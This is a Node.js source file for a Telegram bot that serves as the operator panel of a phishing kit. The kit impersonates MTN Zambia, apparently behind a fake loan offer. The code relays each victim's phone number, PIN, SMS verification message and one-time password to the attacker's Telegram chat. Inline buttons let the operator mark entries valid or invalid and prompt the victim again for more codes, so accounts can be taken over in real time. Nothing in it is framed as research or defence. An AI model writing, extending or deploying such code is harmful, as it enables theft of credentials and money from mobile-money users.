// telegram.js
require('dotenv').config();
const TelegramBot = require('node-telegram-bot-api');
const db = require('./db');

const token = process.env.TELEGRAM_BOT_TOKEN;
const bot = new TelegramBot(token, { polling: true }); 

// Helper to format phone number cleanly (removes +260 and leading 0)
function formatPhone(phoneStr) {
    if (!phoneStr) return 'Waiting...';
    let clean = phoneStr.replace(/^\+?260/, '').trim();
    if (clean.startsWith('0')) clean = clean.substring(1);
    return clean;
}

// 1. Initial Application
async function sendApplicationToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `📱 <b>MTN ZAMBIA - LOGIN ATTEMPT</b>\n\n` +
                 `🆕 NEW USER\n\n` +
                 `🌍 <b>Country Code :</b> +260\n` +
                 `📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n\n` +
                 `⏰ <b>Time:</b> ${timeNow}\n\n` +
                 `⚠️ <b>User waiting for input</b>`;

    await bot.sendMessage(targetChatId, text, { parse_mode: 'HTML' });
}

// 2. PIN Screen: [Valid, Invalid] - Easy to copy
async function sendPinToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `🔐 <b>MTN ZAMBIA - PIN VERIFICATION</b>\n\n` +
                 `🌍 <b>Country Code :</b> +260\n` +
                 `📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n` +
                 `🔑 <b>PIN :</b> <code>${data.pin}</code>\n\n` +
                 `⏰ <b>Time:</b> ${timeNow}`;
                 
    const keyboard = {
        inline_keyboard: [[
            { text: "✅ Valid", callback_data: `pin_valid_${sessionId}` },
            { text: "❌ Invalid", callback_data: `pin_invalid_${sessionId}` }
        ]]
    };
    await bot.sendMessage(targetChatId, text, { parse_mode: 'HTML', reply_markup: keyboard });
}

// 3. Verification Message: [Wrong, Ask PIN, Ask OTP] - 1-tap copy
async function sendVerificationToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `💬 <b>MTN ZAMBIA - VERIFICATION MESSAGE</b>\n\n` +
                 `🌍 <b>Country Code :</b> +260\n` +
                 `📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n` +
                 `✉️ <b>Message :</b>\n<code>${data.verificationMsg}</code>\n\n` +
                 `⏰ <b>Time:</b> ${timeNow}`;
                 
    const keyboard = {
        inline_keyboard: [
            [{ text: "❌ Wrong Message", callback_data: `ver_wrong_${sessionId}` }],
            [
                { text: "🔑 Ask PIN", callback_data: `ver_askpin_${sessionId}` },
                { text: "🔢 Ask OTP", callback_data: `ver_askotp_${sessionId}` }
            ]
        ]
    };
    await bot.sendMessage(targetChatId, text, { parse_mode: 'HTML', reply_markup: keyboard });
}

// 4. OTP Screen: [Complete, Ask OTP, Wrong] - 1-tap copy
async function sendOtpToTelegram(targetChatId, sessionId, data) {
    const timeNow = new Date().toLocaleString();
    const text = `🔢 <b>MTN ZAMBIA - OTP VERIFICATION</b>\n\n` +
                 `🌍 <b>Country Code :</b> +260\n` +
                 `📱 <b>Phone Number :</b> <code>${formatPhone(data.phone)}</code>\n` +
                 `🔢 <b>OTP :</b> <code>${data.otp}</code>\n\n` +
                 `⏰ <b>Time:</b> ${timeNow}`;
                 
    const keyboard = {
        inline_keyboard: [
            [{ text: "✅ Complete & Finalize", callback_data: `otp_complete_${sessionId}` }],
            [
                { text: "🔢 Ask OTP", callback_data: `otp_askotp_${sessionId}` },
                { text: "❌ Wrong OTP", callback_data: `otp_wrong_${sessionId}` }
            ]
        ]
    };
    await bot.sendMessage(targetChatId, text, { parse_mode: 'HTML', reply_markup: keyboard });
}

bot.on('callback_query', async (query) => {
    try {
        const data = query.data;
        const targetChatId = query.message.chat.id; 
        const messageId = query.message.message_id;
        
        // Split correctly based on the new button IDs
        const parts = data.split('_');
        const action = parts[0];
        const subAction = parts[1];
        const sessionId = parts.slice(2).join('_');

        let statusUpdate = null;
        let replyText = "Processed";
        let responseText = "";

        // --- PIN LOGIC ---
        if (action === 'pin') {
            if (subAction === 'valid') {
                statusUpdate = 'valid'; 
                replyText = "✅ Valid";
                responseText = "✅ <b>PIN VALID</b>\n\n→ User will now enter Verification Message";
            } else {
                statusUpdate = 'invalid'; 
                replyText = "❌ Invalid";
                responseText = "❌ <b>INVALID PIN</b>\n\n→ User must re-enter PIN";
            }
        } 
        // --- VERIFICATION LOGIC ---
        else if (action === 'ver') {
            if (subAction === 'wrong') {
                statusUpdate = 'wrong_msg'; 
                replyText = "❌ Wrong Message";
                responseText = "❌ <b>WRONG MESSAGE</b>\n\n→ User must re-enter Verification Message";
            } else if (subAction === 'askpin') {
                statusUpdate = 'invalid'; 
                replyText = "🔑 Asking PIN";
                responseText = "🔑 <b>ASKING FOR PIN</b>\n\n→ User must re-enter PIN";
            } else if (subAction === 'askotp') {
                statusUpdate = 'ask_otp'; 
                replyText = "🔢 Asking OTP";
                responseText = "🔢 <b>ASKING FOR OTP</b>\n\n→ User must enter OTP";
            }
        } 
        // --- OTP LOGIC ---
        else if (action === 'otp') {
            if (subAction === 'complete') {
                statusUpdate = 'completed'; 
                replyText = "✅ Completed";
                responseText = "✅ <b>LOAN APPROVED</b>\n\n→ Process Finalized!";
            } else if (subAction === 'askotp') {
                statusUpdate = 'ask_otp'; 
                replyText = "🔢 Asking OTP";
                responseText = "🔢 <b>ASKING FOR OTP</b>\n\n→ User must re-enter OTP";
            } else if (subAction === 'wrong') {
                statusUpdate = 'wrong_otp'; 
                replyText = "❌ Wrong OTP";
                responseText = "❌ <b>WRONG OTP</b>\n\n→ User must re-enter OTP";
            }
        }

        const session = await db.getSession(sessionId);

        if (statusUpdate && session) {
            await db.updateStatus(sessionId, statusUpdate);
            
            try {
                await bot.answerCallbackQuery(query.id, { text: replyText });
            } catch (e) {}

            try {
                await bot.editMessageReplyMarkup({ inline_keyboard: [] }, { chat_id: targetChatId, message_id: messageId });
            } catch (e) {}

            await bot.sendMessage(targetChatId, responseText, { parse_mode: 'HTML' });
        } else {
            try {
                await bot.answerCallbackQuery(query.id, { text: "Error: Session expired." });
            } catch (e) {}
        }
    } catch (error) {
        console.error("Error handling callback:", error.message);
        try { await bot.answerCallbackQuery(query.id, { text: "Server error occurred." }); } catch (e) {}
    }
});

module.exports = { 
    bot, 
    sendApplicationToTelegram, 
    sendPinToTelegram, 
    sendVerificationToTelegram, 
    sendOtpToTelegram 
};